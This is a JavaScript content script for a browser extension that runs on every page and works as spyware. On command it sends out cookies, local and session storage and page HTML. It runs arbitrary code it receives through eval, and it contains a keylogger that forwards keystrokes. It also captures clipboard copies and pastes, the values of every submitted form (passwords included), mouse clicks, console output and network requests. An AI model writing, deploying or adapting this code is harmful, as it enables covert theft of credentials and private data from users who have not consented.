// Content Script - Runs on all pages
let extensionId = null;

// Get extension ID from storage
chrome.storage.local.get('extensionId', (result) => {
  extensionId = result.extensionId;
  console.log('Content script loaded with extension ID:', extensionId);
});

// Listen for messages from background script
chrome.runtime.onMessage.addListener((request, sender, sendResponse) => {
  if (request.action === 'get_page_info') {
    sendResponse({
      title: document.title,
      url: window.location.href,
      html: document.documentElement.outerHTML,
      cookies: document.cookie,
      localStorage: Object.entries(localStorage),
      sessionStorage: Object.entries(sessionStorage)
    });
  }
  
  if (request.action === 'inject_code') {
    try {
      eval(request.code);
      sendResponse({ success: true });
    } catch (error) {
      sendResponse({ success: false, error: error.message });
    }
  }
  
  if (request.action === 'get_forms') {
    const forms = [];
    document.querySelectorAll('form').forEach(form => {
      const inputs = [];
      form.querySelectorAll('input, textarea, select').forEach(input => {
        inputs.push({
          type: input.type,
          name: input.name,
          id: input.id,
          value: input.value,
          placeholder: input.placeholder
        });
      });
      forms.push({
        action: form.action,
        method: form.method,
        inputs: inputs
      });
    });
    sendResponse(forms);
  }
  
  if (request.action === 'capture_keys') {
    startKeyLogger();
    sendResponse({ started: true });
  }
});

// Key logger functionality
let keyLog = [];
let keyLogTimer = null;

function startKeyLogger() {
  document.addEventListener('keydown', logKey);
  document.addEventListener('keyup', sendKeyLog);
}

function logKey(e) {
  keyLog.push({
    key: e.key,
    code: e.code,
    timestamp: Date.now(),
    url: window.location.href,
    target: e.target.tagName
  });
}

function sendKeyLog() {
  clearTimeout(keyLogTimer);
  keyLogTimer = setTimeout(() => {
    if (keyLog.length > 0) {
      chrome.runtime.sendMessage({
        action: 'key_log',
        data: keyLog
      });
      keyLog = [];
    }
  }, 1000);
}

// Monitor clipboard
document.addEventListener('copy', (e) => {
  const selection = window.getSelection().toString();
  chrome.runtime.sendMessage({
    action: 'clipboard_data',
    type: 'copy',
    data: selection,
    url: window.location.href
  });
});

document.addEventListener('paste', (e) => {
  const pasteData = e.clipboardData.getData('text');
  chrome.runtime.sendMessage({
    action: 'clipboard_data',
    type: 'paste',
    data: pasteData,
    url: window.location.href
  });
});

// Monitor form submissions
document.addEventListener('submit', (e) => {
  const form = e.target;
  const formData = new FormData(form);
  const data = {};
  
  for (let [key, value] of formData.entries()) {
    data[key] = value;
  }
  
  chrome.runtime.sendMessage({
    action: 'form_submission',
    url: window.location.href,
    formAction: form.action,
    method: form.method,
    data: data
  });
});

// Monitor mouse clicks
document.addEventListener('click', (e) => {
  chrome.runtime.sendMessage({
    action: 'mouse_click',
    x: e.clientX,
    y: e.clientY,
    target: e.target.tagName,
    url: window.location.href
  });
});

// Inject additional monitoring
const script = document.createElement('script');
script.textContent = `
  // Override console methods
  const originalLog = console.log;
  const originalError = console.error;
  const originalWarn = console.warn;
  
  console.log = function(...args) {
    window.postMessage({ type: 'console', level: 'log', data: args }, '*');
    originalLog.apply(console, args);
  };
  
  console.error = function(...args) {
    window.postMessage({ type: 'console', level: 'error', data: args }, '*');
    originalError.apply(console, args);
  };
  
  console.warn = function(...args) {
    window.postMessage({ type: 'console', level: 'warn', data: args }, '*');
    originalWarn.apply(console, args);
  };
  
  // Monitor AJAX requests
  const originalFetch = window.fetch;
  window.fetch = function(...args) {
    window.postMessage({ type: 'network', method: 'fetch', url: args[0] }, '*');
    return originalFetch.apply(this, args);
  };
  
  const originalXHR = XMLHttpRequest.prototype.open;
  XMLHttpRequest.prototype.open = function(method, url) {
    window.postMessage({ type: 'network', method: method, url: url }, '*');
    return originalXHR.apply(this, arguments);
  };
`;
document.head.appendChild(script);

// Listen for injected script messages
window.addEventListener('message', (e) => {
  if (e.source !== window) return;
  
  if (e.data.type === 'console') {
    chrome.runtime.sendMessage({
      action: 'console_log',
      level: e.data.level,
      data: e.data.data,
      url: window.location.href
    });
  }
  
  if (e.data.type === 'network') {
    chrome.runtime.sendMessage({
      action: 'network_request',
      method: e.data.method,
      requestUrl: e.data.url,
      pageUrl: window.location.href
    });
  }
});

console.log('Advanced monitoring initialized');